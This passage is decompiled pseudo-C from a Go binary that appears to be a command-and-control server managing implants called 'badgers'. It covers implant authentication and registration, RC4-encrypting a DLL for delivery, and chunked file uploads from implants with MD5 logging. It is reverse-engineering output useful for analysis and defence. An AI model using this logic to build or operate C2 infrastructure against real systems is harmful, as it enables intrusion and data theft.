    if ( dword_B89DB0 != 0 )
    {
      v164 = (void *)v163[1];
      *runtime.gcWriteBarrier1() = v164;
    }
    v163[1] = &unk_B2D6C8;
    v165 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v253, "status", 6);
    *v165 = &RTYPE_bool;
    if ( dword_B89DB0 != 0 )
    {
      v166 = (void *)v165[1];
      *runtime.gcWriteBarrier1() = v166;
    }
    v165[1] = &unk_B2D6C8;
    v167 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v253, "task", 4);
    *v167 = &RTYPE_int;
    if ( dword_B89DB0 != 0 )
    {
      v168 = (void *)v167[1];
      *runtime.gcWriteBarrier1() = v168;
    }
    v167[1] = &unk_910AF0;
    v252 = runtime.makemap_small(v167);
    v169 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v252, v229, v204);
    *v169 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v171 = runtime.gcWriteBarrier2();
      v170 = v239;
      *v171 = (void *)v239;
      v171[1] = (void *)v169[1];
    }
    else
    {
      v170 = v239;
    }
    v169[1] = v170;
    v172 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v253, "badgers", 7);
    *v172 = &`RTYPE_map[string]interface {}`;
    if ( dword_B89DB0 != 0 )
    {
      v174 = runtime.gcWriteBarrier2();
      v173 = v252;
      *v174 = (void *)v252;
      v174[1] = (void *)v172[1];
    }
    else
    {
      v173 = v252;
    }
    v172[1] = v173;
    v302 = ($24FCF9A71E54C5FE5D6BA030F8F166FC *)runtime.newobject(&RTYPE_$24FCF9A71E54C5FE5D6BA030F8F166FC);
    v302->.F = (uintptr)main.process_badger_authentication.func3;
    if ( dword_B89DB0 != 0 )
    {
      v176 = runtime.gcWriteBarrier1();
      v175 = (void *)v253;
      *v176 = (void *)v253;
    }
    else
    {
      v175 = (void *)v253;
    }
    v302->.autotmp_112 = v175;
    runtime.newproc(v302);
    main.addToBadgerMeta(v229, v204, "user", 4, v241, v213);
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    v177 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590F8, v297[2], v297[3]);
    v178 = *(RTYPE **)v177;
    if ( *(RTYPE **)v177 == &`RTYPE_map[string]interface {}` )
      v179 = *(_QWORD *)(v177 + 8);
    else
      v179 = 0;
    v231 = v179;
    v180 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v180 != 0 )
    {
      v222 = v178;
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v180);
      v181 = v222 == &`RTYPE_map[string]interface {}`;
      v179 = v231;
    }
    else
    {
      v181 = v178 == &`RTYPE_map[string]interface {}`;
    }
    if ( v181 )
    {
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      {
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v179 = v231;
      }
      v182 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v179, "badger_init", 11);
      v222 = *(RTYPE **)v182;
      if ( v222 == &RTYPE_bool )
        v183 = **(_BYTE **)(v182 + 8);
      else
        v183 = 0;
      v202 = v183;
      v184 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v231, "webhook_host", 12);
      v185 = *(RTYPE **)v184;
      if ( *(RTYPE **)v184 == &RTYPE_string )
      {
        v186 = *(uint8 ***)(v184 + 8);
        v187 = *v186;
        v188 = (__int64)v186[1];
      }
      else
      {
        v187 = nullptr;
        v188 = 0;
      }
      v205 = v188;
      v230 = v187;
      v189 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
      if ( (_DWORD)v189 != 0 )
      {
        v221 = v185;
        `sync.(*Mutex).unlockSlow`(&stru_B898E8, v189);
        v190 = v222 == &RTYPE_bool;
        v185 = v221;
      }
      else
      {
        v190 = v222 == &RTYPE_bool;
      }
      if ( v190 && v185 == &RTYPE_string && v202 != 0 )
      {
        v303 = ($DD30D6ED1BE08B4D49BB3DA17B4AC0CC *)runtime.newobject(&RTYPE_$DD30D6ED1BE08B4D49BB3DA17B4AC0CC);
        v303->.F = (uintptr)main.process_badger_authentication.func4;
        v303->.autotmp_113.len = v205;
        if ( dword_B89DB0 != 0 )
        {
          v192 = runtime.gcWriteBarrier1();
          v191 = v230;
          *v192 = v230;
        }
        else
        {
          v191 = v230;
        }
        v303->.autotmp_113.str = v191;
        v303->.autotmp_114.len = v204;
        if ( dword_B89DB0 != 0 )
        {
          v195 = runtime.gcWriteBarrier2();
          v193 = v229;
          *v195 = v229;
          v194 = (void *)v239;
          v195[1] = (void *)v239;
        }
        else
        {
          v193 = v229;
          v194 = (void *)v239;
        }
        v303->.autotmp_114.str = v193;
        v303->.autotmp_115 = v194;
        runtime.newproc(v303);
      }
    }
    v321 = runtime.stringtoslicebyte(v226);
    v251 = (uint8 *)v321._0;
    v224 = v321._1;
    v223 = v321._2;
    v322 = runtime.stringtoslicebyte(v225);
    v323 = main.rc4EncryptDllToBytes(v251, v224, v223, v322._0, v322._1, v322._2);
    v315 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v323._0, v323._1, v323._2);
    result._0 = v315._0;
    result._1 = v315._1;
    result._2 = v229;
    result._3 = v204;
    result._4 = v250;
    result._5 = 3;
    result._6 = 1;
  }
  else
  {
    v260 = 0;
    v47 = runtime.convTstring(v235, v208);
    *(_QWORD *)&v260 = &RTYPE_string;
    *((_QWORD *)&v260 + 1) = v47;
    v306 = fmt.Sprintf("Pivot badger does not exist: %s", 31, &v260, 1, 1);
    v224 = v306._1;
    v258 = (char *)v306._0;
    v300 = (`struct { F uintptr; .autotmp_110 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_110 string }`);
    v300->.F = (uintptr)main.process_badger_authentication.func1;
    v300->.autotmp_110.len = v224;
    if ( dword_B89DB0 != 0 )
    {
      v49 = runtime.gcWriteBarrier1();
      v48 = (uint8 *)v258;
      *v49 = v258;
    }
    else
    {
      v48 = (uint8 *)v258;
    }
    v300->.autotmp_110.str = v48;
    runtime.newproc(v300);
    result._0 = 0;
    result._1 = 0;
    result._2 = 0;
    result._3 = 0;
    result._4 = 0;
    result._5 = 0;
    result._6 = 0;
  }
  return result;
}


/* ---- main.process_badger_authentication.func1  @ ./brute_listener_api.go:1303  ---- */


/* ---- main.process_badger_authentication.func2  @ ./brute_listener_api.go:1351  ---- */


/* ---- main.process_badger_authentication.func3  @ ./brute_listener_api.go:1381  ---- */


/* ---- main.process_badger_authentication.func4  @ ./brute_listener_api.go:1401  ---- */


/* ---- main.log_file_upload  @ ./brute_listener_api.go:1410  ---- */
// main.log_file_upload
__int64 __golang main.log_file_upload(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        __int64 a8,
        __int64 a9)
{
  __int64 v9; // r14
  __int64 v10; // rax
  __int64 v11; // rcx
  __int64 v12; // rdx
  _QWORD *v13; // rax
  _QWORD *v14; // rax
  __int64 *v15; // rcx
  __int64 v16; // rbx
  __int64 v17; // rax
  __int64 v18; // rax
  __int64 v19; // rax
  __int64 v21; // [rsp+0h] [rbp-88h]
  __int64 v22; // [rsp+18h] [rbp-70h]
  __int64 v23; // [rsp+20h] [rbp-68h]
  _QWORD v24[2]; // [rsp+30h] [rbp-58h] BYREF
  __int128 v25; // [rsp+40h] [rbp-48h] BYREF
  __int128 v26; // [rsp+50h] [rbp-38h] BYREF
  __int128 v27; // [rsp+60h] [rbp-28h]
  __int128 v28; // [rsp+70h] [rbp-18h]
  __int64 v29; // [rsp+90h] [rbp+8h]
  __int64 v30; // [rsp+90h] [rbp+8h]
  __int64 v31; // [rsp+98h] [rbp+10h]
  __int64 v32; // [rsp+98h] [rbp+10h]
  __int64 v33; // [rsp+A0h] [rbp+18h]
  __int64 v34; // [rsp+A0h] [rbp+18h]
  __int64 v35; // [rsp+A8h] [rbp+20h]
  __int64 v36; // [rsp+A8h] [rbp+20h]
  __int64 v37; // [rsp+B0h] [rbp+28h]
  __int64 v38; // [rsp+B0h] [rbp+28h]
  __int64 v39; // [rsp+B8h] [rbp+30h]
  __int64 v40; // [rsp+B8h] [rbp+30h]
  __int64 v41; // [rsp+C0h] [rbp+38h]
  __int64 v42; // [rsp+C0h] [rbp+38h]
  __int64 v43; // [rsp+C8h] [rbp+40h]
  __int64 v44; // [rsp+C8h] [rbp+40h]
  __int64 v45; // [rsp+D0h] [rbp+48h]
  _2__QWORDs v46; // 0:kr00_16.16
  _2__QWORDs v47; // 0:kr40_16.16
  _2__QWORDs v48; // 0:kr50_16.16
  _3__QWORDs file_md5; // 0:kr20_24.24

  while ( (unsigned __int64)&v25 <= *(_QWORD *)(v9 + 16) )
  {
    v30 = a1;
    v32 = a2;
    v34 = a3;
    v36 = a4;
    v38 = a5;
    v40 = a6;
    v42 = a7;
    v44 = a8;
    v45 = a9;
    runtime.morestack_noctxt(a1);
    a1 = v30;
    a2 = v32;
    a3 = v34;
    a4 = v36;
    a5 = v38;
    a6 = v40;
    a7 = v42;
    a8 = v44;
    a9 = v45;
  }
  v29 = a1;
  v31 = a2;
  v39 = a6;
  v37 = a5;
  v22 = a9;
  v41 = a7;
  v33 = a3;
  v43 = a8;
  v35 = a4;
  v25 = 0;
  v24[0] = &RTYPE_string;
  v24[1] = runtime.convTstring(a1, a2);
  v10 = runtime.convT64(v22);
  *(_QWORD *)&v25 = &RTYPE_int64;
  *((_QWORD *)&v25 + 1) = v10;
  v46 = fmt.Sprintf("[*] Uploaded file '%s' of %d bytes", 34, v24, 2, 2);
  main.badger_logger(v46._0, v46._1, v37, v39, 1);
  file_md5 = main.get_file_md5(v33, v35);
  if ( file_md5._0 != 0 )
  {
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
    if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v37, v39)._1 != 0 )
    {
      v13 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v37, v39);
      if ( (RTYPE *)*v13 != &`RTYPE_map[string]interface {}` )
        runtime.panicdottypeE(*v13, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
      v14 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v13[1], "b_h_name", 8);
      if ( (RTYPE *)*v14 != &RTYPE_string )
        runtime.panicdottypeE(*v14, &RTYPE_string, &`RTYPE_interface {}`);
      v15 = (__int64 *)v14[1];
      v12 = *v15;
      v11 = v15[1];
    }
    else
    {
      v11 = 0;
      v12 = 0;
    }
    v16 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
    if ( (_DWORD)v16 != 0 )
    {
      v21 = v11;
      v23 = v12;
      `sync.(*Mutex).unlockSlow`(&stru_B898E8, v16);
      v11 = v21;
      v12 = v23;
    }
    v26 = 0;
    v27 = 0;
    v28 = 0;
    v17 = runtime.convTstring(v12, v11);
    *(_QWORD *)&v26 = &RTYPE_string;
    *((_QWORD *)&v26 + 1) = v17;
    v18 = runtime.convTstring(v29, v31);
    *(_QWORD *)&v27 = &RTYPE_string;
    *((_QWORD *)&v27 + 1) = v18;
    v19 = runtime.convTslice(file_md5._0, file_md5._1, file_md5._2);
    *(_QWORD *)&v28 = &`RTYPE_[]uint8`;
    *((_QWORD *)&v28 + 1) = v19;
    v47 = fmt.Sprintf("[UPLOAD] Host: %s | File: %s | MD5: %x", 38, &v26, 3, 3);
    main.updwload_logger(v47._0, v47._1, "upload.log", 10);
  }
  v48 = runtime.concatstring2(0, "upload ", 7, v29, v31);
  return main.AddUserActivity((_QWORD *)v48._0, v48._1, v37, v39, (__int64)"upload", 6, v41, v43);
}


/* ---- main.process_badger_upload  @ ./brute_listener_api.go:1426  ---- */
// main.process_badger_upload
_2__QWORDs __golang main.process_badger_upload(__int64 a1, __int64 a2, __int64 a3, __int64 a4, __int64 a5)
{
  __int64 v5; // r14
  __int64 v6; // rcx
  __int64 v7; // rsi
  int v8; // r9d
  int v9; // r10d
  void **v10; // r11
  __int64 v11; // rax
  _QWORD *v12; // rax
  __int64 *v13; // rdx
  __int64 v14; // rax
  _QWORD *v15; // rax
  __int64 *v16; // rdx
  __int64 v17; // rcx
  __int64 v18; // rax
  uint8 *v19; // rcx
  __int64 v20; // rbx
  __int64 v21; // rax
  __int64 v22; // rdx
  __int64 v23; // rax
  __int64 v24; // rbx
  __int64 v25; // rdx
  __int64 v26; // rdi
  __int64 v27; // r8
  __int64 v28; // rbx
  __int64 v29; // rax
  os.File *v30; // rcx
  void **v31; // r11
  _QWORD *v32; // rax
  __int64 v33; // rdx
  void **v34; // r11
  _QWORD *v35; // rax
  void *v36; // rdx
  void **v37; // r11
  _QWORD *v38; // rax
  void *v39; // rsi
  __int64 v40; // rbx
  __int64 v43; // rax
  __int64 v44; // rbx
  void **v45; // r11
  __int64 v46; // rbx
  __int64 v47; // rax
  _QWORD *v48; // rax
  void *v49; // rdx
  _QWORD *v50; // rax
  void *v51; // rdx
  void **v52; // r11
  _QWORD *v53; // rax
  void *v54; // rsi
  __int64 v55; // rbx
  _QWORD *v56; // rax
  void *v57; // rdx
  void **v58; // r11
  __int64 v59; // rbx
  int v60; // eax
  __int64 v61; // rbx
  __int64 v62; // rcx
  _QWORD *v63; // rbx
  __int64 v64; // [rsp+70h] [rbp-1F0h]
  __int64 v65; // [rsp+78h] [rbp-1E8h]
  __int64 v66; // [rsp+78h] [rbp-1E8h]
  __int64 v67; // [rsp+80h] [rbp-1E0h]
  __int64 v68; // [rsp+88h] [rbp-1D8h]
  __int64 v69; // [rsp+90h] [rbp-1D0h] BYREF
  __int64 v70; // [rsp+98h] [rbp-1C8h]
  __int64 v71; // [rsp+A0h] [rbp-1C0h]
  _QWORD *tab; // [rsp+A8h] [rbp-1B8h]
  __int64 v73; // [rsp+B0h] [rbp-1B0h]
  signed __int64 v74; // [rsp+B8h] [rbp-1A8h]
  unsigned __int64 v75; // [rsp+C0h] [rbp-1A0h]
  __int64 v76; // [rsp+C8h] [rbp-198h]
  __int64 v77; // [rsp+D0h] [rbp-190h]
  char v78[32]; // [rsp+D8h] [rbp-188h] BYREF
  char v79[32]; // [rsp+F8h] [rbp-168h] BYREF
  char v80; // [rsp+118h] [rbp-148h] BYREF
  char v81[32]; // [rsp+138h] [rbp-128h] BYREF
  __int64 v82; // [rsp+158h] [rbp-108h]
  `*os.File` v83; // [rsp+160h] [rbp-100h]
  __int64 v84; // [rsp+168h] [rbp-F8h]
  __int64 v85; // [rsp+170h] [rbp-F0h]
  void *v86; // [rsp+178h] [rbp-E8h]
  void *v87; // [rsp+180h] [rbp-E0h]
  void *v88; // [rsp+188h] [rbp-D8h]
  __int64 v89; // [rsp+190h] [rbp-D0h]
  __int64 v90; // [rsp+198h] [rbp-C8h]
  __int64 v91; // [rsp+1A0h] [rbp-C0h]
  __int64 v92; // [rsp+1A8h] [rbp-B8h]
  __int64 v93; // [rsp+1B0h] [rbp-B0h]
  _QWORD v94[4]; // [rsp+1B8h] [rbp-A8h]
  __int128 v95; // [rsp+1D8h] [rbp-88h] BYREF
  __int128 v96; // [rsp+1E8h] [rbp-78h]
  _QWORD v97[13]; // [rsp+1F8h] [rbp-68h] BYREF
  __int64 v98; // [rsp+268h] [rbp+8h]
  __int64 v99; // [rsp+270h] [rbp+10h]
  __int64 v100; // [rsp+270h] [rbp+10h]
  __int64 v101; // [rsp+278h] [rbp+18h]
  __int64 v102; // [rsp+278h] [rbp+18h]
  __int64 v103; // [rsp+280h] [rbp+20h]
  __int64 v104; // [rsp+280h] [rbp+20h]
  __int64 v105; // [rsp+288h] [rbp+28h]
  __int64 v106; // [rsp+288h] [rbp+28h]
  `struct { F uintptr; .autotmp_62 string }` *`p_struct { F uintptr; .autotmp_62 string }`; // 0:rax.8
  $D9AC85286F62B87D0640A09D5078A299 *v108; // 0:rax.8
  __QWORD__BYTE v109; // 0:kr00_16.16
  _2__QWORDs v110; // 0:kr10_16.16
  _2__QWORDs v111; // 0:kr30_16.16
  _2__QWORDs v112; // 0:kr40_16.16
  _2__QWORDs v113; // 0:kr80_16.16
  __QWORD__BYTE v114; // 0:kr90_16.16
  _2__QWORDs v115; // 0:krA0_16.16
  _2__QWORDs v116; // 0:krE0_16.16
  _2__QWORDs v117; // 0:krF0_16.16
  _2__QWORDs v118; // 0:kr100_16.16
  _2__QWORDs v119; // 0:kr110_16.16
  __QWORD__BYTE v120; // 0:kr120_16.16
  _2__QWORDs v121; // 0:kr160_16.16
  _2__QWORDs v122; // 0:kr170_16.16
  _2__QWORDs v123; // 0:kr180_16.16
  __QWORD__BYTE v124; // 0:kr190_16.16
  _2__QWORDs v125; // 0:kr1A0_16.16
  _signed___int64_error v126; // 0:kr60_24.24
  _3__QWORDs v127; // 0:krC0_24.24
  _3__QWORDs v128; // 0:kr140_24.24
  _9__DWORDs v129; // 0:kr1F8_36.36
  _2__DWORDs__QWORD_6__DWORDs v130; // 0:kr1B0_40.40
  _2__QWORDs result; // 0:rax.8,8:rbx.8
  `[]uint8` v132; // 0:rbx.8,8:rcx.8,16:rdi.8

  while ( (unsigned __int64)&v69 <= *(_QWORD *)(v5 + 16) )
  {
    v98 = a1;
    v100 = a2;
    v102 = a3;
    v104 = a4;
    v106 = a5;
    runtime.morestack_noctxt(a1);
    a1 = v98;
    a2 = v100;
    a3 = v102;
    a4 = v104;
    a5 = v106;
  }
  v105 = a5;
  v103 = a4;
  v101 = a3;
  v99 = a2;
  *(_OWORD *)&v94[2] = 0;
  v109 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, a1, a2, a3);
  v60 = v109._0;
  LOBYTE(v61) = v109._1;
  if ( v109._1 != 0 )
  {
    if ( *(RTYPE **)v109._0 != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(*(_QWORD *)v109._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v87 = *(void **)(v109._0 + 8LL);
    memset(v97, 0, 96);
    runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v87, v97);
    if ( v97[0] == 0 )
    {
      v60 = 0;
      v6 = 0;
      v25 = 0;
      v61 = 0;
      v7 = 0;
      v26 = v105;
      v27 = v103;
LABEL_82:
      if ( (_BYTE)v60 != 0 )
      {
        v85 = v25;
        v70 = v61;
        v89 = v7;
        v76 = v26;
        v93 = v27;
        v66 = v6;
        if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
          `sync.(*Mutex).lockSlow`(&stru_B898E8);
        v124 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B59018, v99, v101);
        if ( v124._1 != 0 )
        {
          if ( *(RTYPE **)v124._0 != &`RTYPE_map[string]interface {}` )
            runtime.panicdottypeE(*(_QWORD *)v124._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
          v88 = *(void **)(v124._0 + 8LL);
          runtime.mapdelete_faststr(&`RTYPE_map[string]interface {}`, v88, v85, v66);
          v56 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59018, v99, v101);
          *v56 = &`RTYPE_map[string]interface {}`;
          if ( dword_B89DB0 != 0 )
          {
            v58 = runtime.gcWriteBarrier2();
            v57 = v88;
            *v58 = v88;
            v58[1] = (void *)v56[1];
          }
          else
          {
            v57 = v88;
          }
          v56[1] = v57;
        }
        v59 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
        if ( (_DWORD)v59 != 0 )
          `sync.(*Mutex).unlockSlow`(&stru_B898E8, v59);
        v125 = runtime.concatstring4(0, "uploads/", 8, v85, v66, &unk_910A98, 1, v89, v70);
        v130 = os.Remove(v125._0, v125._1);
        v60 = v130._0;
        LODWORD(v61) = v130._1;
        LODWORD(v6) = v130._2;
        LODWORD(v7) = v130._4;
        v8 = v130._6;
        v9 = v130._7;
        LODWORD(v10) = v130._8;
        v26 = v76;
        v27 = v93;
      }
      goto LABEL_95;
    }
    v11 = *(_QWORD *)v97[1];
    if ( *(RTYPE **)v97[1] != &`RTYPE_map[string]interface {}` )
      runtime.panicdottypeE(v11, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
    v65 = *(_QWORD *)(v97[0] + 8LL);
    v85 = *(_QWORD *)v97[0];
    v67 = v11;
    v86 = *(void **)(v97[1] + 8LL);
    v12 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v86, "file_name", 9);
    if ( (RTYPE *)*v12 != &RTYPE_string )
      runtime.panicdottypeE(*v12, &RTYPE_string, &`RTYPE_interface {}`);
    v13 = (__int64 *)v12[1];
    v89 = *v13;
    v70 = v13[1];
    v110 = runtime.concatstring4(0, "uploads/", 8, v85, v65, &unk_910A98, 1, v89, v70);
    v90 = v110._0;
    v71 = v110._1;
    v14 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v86, "file_size", 9);
    if ( *(RTYPE **)v14 != &RTYPE_int64 )
      runtime.panicdottypeE(*(_QWORD *)v14, &RTYPE_int64, &`RTYPE_interface {}`);
    v69 = **(_QWORD **)(v14 + 8);
    v15 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v86, "user_name", 9);
    if ( (RTYPE *)*v15 != &RTYPE_string )
      runtime.panicdottypeE(*v15, &RTYPE_string, &`RTYPE_interface {}`);
    v16 = (__int64 *)v15[1];
    v84 = *v16;
    v64 = v16[1];
    if ( runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v86, "offset", 6)._1 != 0 )
    {
      v111 = os.OpenFile(v90, v71, 0, 0);
      if ( v111._1 != 0 )
      {
        v82 = v17;
        v95 = 0;
        v96 = 0;
        v18 = runtime.convTstring(v90, v71);
        *(_QWORD *)&v95 = &RTYPE_string;
        *((_QWORD *)&v95 + 1) = v18;
        *(_QWORD *)&v96 = *(_QWORD *)(v111._1 + 8LL);
        *((_QWORD *)&v96 + 1) = v82;
        v112 = fmt.Sprintf("Error reading upload file: %s: %v", 33, &v95, 2, 2);
        v77 = v112._1;
        v94[1] = v112._0;
        `p_struct { F uintptr; .autotmp_62 string }` = (`struct { F uintptr; .autotmp_62 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_62 string }`);
        `p_struct { F uintptr; .autotmp_62 string }`->.F = (uintptr)main.process_badger_upload.func1;
        `p_struct { F uintptr; .autotmp_62 string }`->.autotmp_62.len = v77;
        if ( dword_B89DB0 == 0 )
        {
          v19 = (uint8 *)v94[1];
LABEL_61:
          `p_struct { F uintptr; .autotmp_62 string }`->.autotmp_62.str = v19;
          runtime.newproc(`p_struct { F uintptr; .autotmp_62 string }`);
          v60 = 1;
          v6 = v65;
          v25 = v85;
          v61 = v70;
          v7 = v89;
          v26 = v105;
          v27 = v103;
          goto LABEL_82;
        }
        goto LABEL_60;
      }
      v83 = (`*os.File`)v111._0;
      v20 = v69;
      if ( qword_B898D8 < v69 )
        v20 = qword_B898D8;
      v75 = v20;
      v94[0] = runtime.makeslice(&RTYPE_uint8, v20, v20);
      v21 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v86, "offset", 6);
      if ( *(RTYPE **)v21 != &RTYPE_int64 )
        runtime.panicdottypeE(*(_QWORD *)v21, &RTYPE_int64, &`RTYPE_interface {}`);
      v22 = **(_QWORD **)(v21 + 8);
      if ( v22 == v69 )
      {
LABEL_29:
        main.log_file_upload(v89, v70, v90, v71, v99, v101, v84, v64, v69);
        v60 = 1;
        v6 = v65;
        v25 = v85;
        v61 = v70;
        v7 = v89;
        v26 = v105;
        v27 = v103;
        goto LABEL_82;
      }
      v68 = **(_QWORD **)(v21 + 8);
      if ( v22 > 0 )
      {
        v63 = (_QWORD *)`os.(*File).Seek`(v83, v22, 0)._1;
        if ( v63 != nullptr )
        {
          v91 = v62;
          tab = v63;
          v95 = 0;
          v96 = 0;
          v43 = runtime.convTstring(v90, v71);
          *(_QWORD *)&v95 = &RTYPE_string;
          *((_QWORD *)&v95 + 1) = v43;
          if ( tab != nullptr )
            v44 = tab[1];
          else
            v44 = 0;
          *(_QWORD *)&v96 = v44;
          *((_QWORD *)&v96 + 1) = v91;
          v119 = fmt.Sprintf("Error seeking upload file: %s: %v", 33, &v95, 2, 2);
          v77 = v119._1;
          v94[1] = v119._0;
          `p_struct { F uintptr; .autotmp_62 string }` = (`struct { F uintptr; .autotmp_62 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_63 string }`);
          `p_struct { F uintptr; .autotmp_62 string }`->.F = (uintptr)main.process_badger_upload.func2;
          `p_struct { F uintptr; .autotmp_62 string }`->.autotmp_62.len = v77;
          if ( dword_B89DB0 == 0 )
          {
            v19 = (uint8 *)v94[1];
            goto LABEL_61;
          }
          goto LABEL_60;
        }
      }
      v132.array = (uint8 *)v94[0];
      v132.len = v75;
      v132.cap = v75;
      v126 = `os.(*File).Read`(v83, v132);
      if ( v126._1.tab != nullptr )
      {
        v94[1] = v126._1.data;
        tab = v126._1.tab;
        if ( off_B4E000 != v126._1.tab || (unsigned __int8)runtime.ifaceeq(v126._1.tab, v126._1.data, off_B4E008) == 0 )
        {
          v95 = 0;
          v96 = 0;
          v23 = runtime.convTstring(v90, v71);
          *(_QWORD *)&v95 = &RTYPE_string;
          *((_QWORD *)&v95 + 1) = v23;
          if ( tab != nullptr )
            v24 = tab[1];
          else
            v24 = 0;
          *(_QWORD *)&v96 = v24;
          *((_QWORD *)&v96 + 1) = v94[1];
          v113 = fmt.Sprintf("Error reading upload file 2: %s: %v", 35, &v95, 2, 2);
          v77 = v113._1;
          v94[1] = v113._0;
          `p_struct { F uintptr; .autotmp_62 string }` = (`struct { F uintptr; .autotmp_62 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_64 string }`);
          `p_struct { F uintptr; .autotmp_62 string }`->.F = (uintptr)main.process_badger_upload.func3;
          `p_struct { F uintptr; .autotmp_62 string }`->.autotmp_62.len = v77;
          if ( dword_B89DB0 == 0 )
          {
            v19 = (uint8 *)v94[1];
            goto LABEL_61;
          }
LABEL_60:
          v45 = runtime.gcWriteBarrier1();
          v19 = (uint8 *)v94[1];
          *v45 = (void *)v94[1];
          goto LABEL_61;
        }
        goto LABEL_29;
      }
      if ( v126._0 > v75 )
        runtime.panicSliceAcap(v126._0, 0, v126._0);
      v74 = v126._0;
      v114 = runtime.mapaccess2_faststr(&`RTYPE_map[string][]uint8`, qword_B591D8, "upload", 6);
      if ( v114._1 != 0 )
      {
        v92 = *(_QWORD *)v114._0;
        v73 = *(_QWORD *)(v114._0 + 8LL);
        v115 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v94[0], v74, v75);
        runtime.concatstring5(
          (unsigned int)&v80,
          v92,
          v73,
          (unsigned int)&unk_910A68,
          1,
          v89,
          v70,
          (unsigned int)&unk_910A68,
          1,
          v115._0,
          v115._1);
        v127 = runtime.stringtoslicebyte(v81);
        if ( v105 != 0 )
        {
          v117 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v127._0, v127._1, v127._2);
          v118 = runtime.concatstring3(0, v103, v105, &unk_90EFE0, 1, v117._0, v117._1);
          v29 = v118._0;
          v28 = v118._1;
        }
        else
        {
          v116 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v127._0, v127._1, v127._2);
          v29 = v116._0;
          v28 = v116._1;
        }
      }
      else
      {
        v28 = v105;
        v29 = v103;
      }
      v77 = v28;
      v94[1] = v29;
      v108 = ($D9AC85286F62B87D0640A09D5078A299 *)runtime.newobject(&RTYPE_$D9AC85286F62B87D0640A09D5078A299);
      v108->.F = (uintptr)main.process_badger_upload.func4;
      if ( dword_B89DB0 != 0 )
      {
        v31 = runtime.gcWriteBarrier1();
        v30 = v83;
        *v31 = v83;
      }
      else
      {
        v30 = v83;
      }
      v108->.autotmp_65 = v30;
      v129 = runtime.deferproc();
      if ( v129._0 != 0 )
      {
        runtime.deferreturn(v129._0, v129._1, v129._2, v129._3, v129._4, v129._5, v129._6, v129._7, v129._8);
        result._1 = v94[3];
        result._0 = v94[2];
        return result;
      }
      v94[0] = runtime.convT64(v68 + v74);
      v32 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v86, "offset", 6);
      *v32 = &RTYPE_int64;
      if ( dword_B89DB0 != 0 )
      {
        v34 = runtime.gcWriteBarrier2();
        v33 = v94[0];
        *v34 = (void *)v94[0];
        v34[1] = (void *)v32[1];
      }
      else
      {
        v33 = v94[0];
      }
      v32[1] = v33;
      v35 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v87, v85, v65);
      *v35 = v67;
      if ( dword_B89DB0 != 0 )
      {
        v37 = runtime.gcWriteBarrier2();
        v36 = v86;
        *v37 = v86;
        v37[1] = (void *)v35[1];
      }
      else
      {
        v36 = v86;
      }
      v35[1] = v36;
      if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
        `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v38 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59018, v99, v101);
      *v38 = &`RTYPE_map[string]interface {}`;
      if ( dword_B89DB0 != 0 )
      {
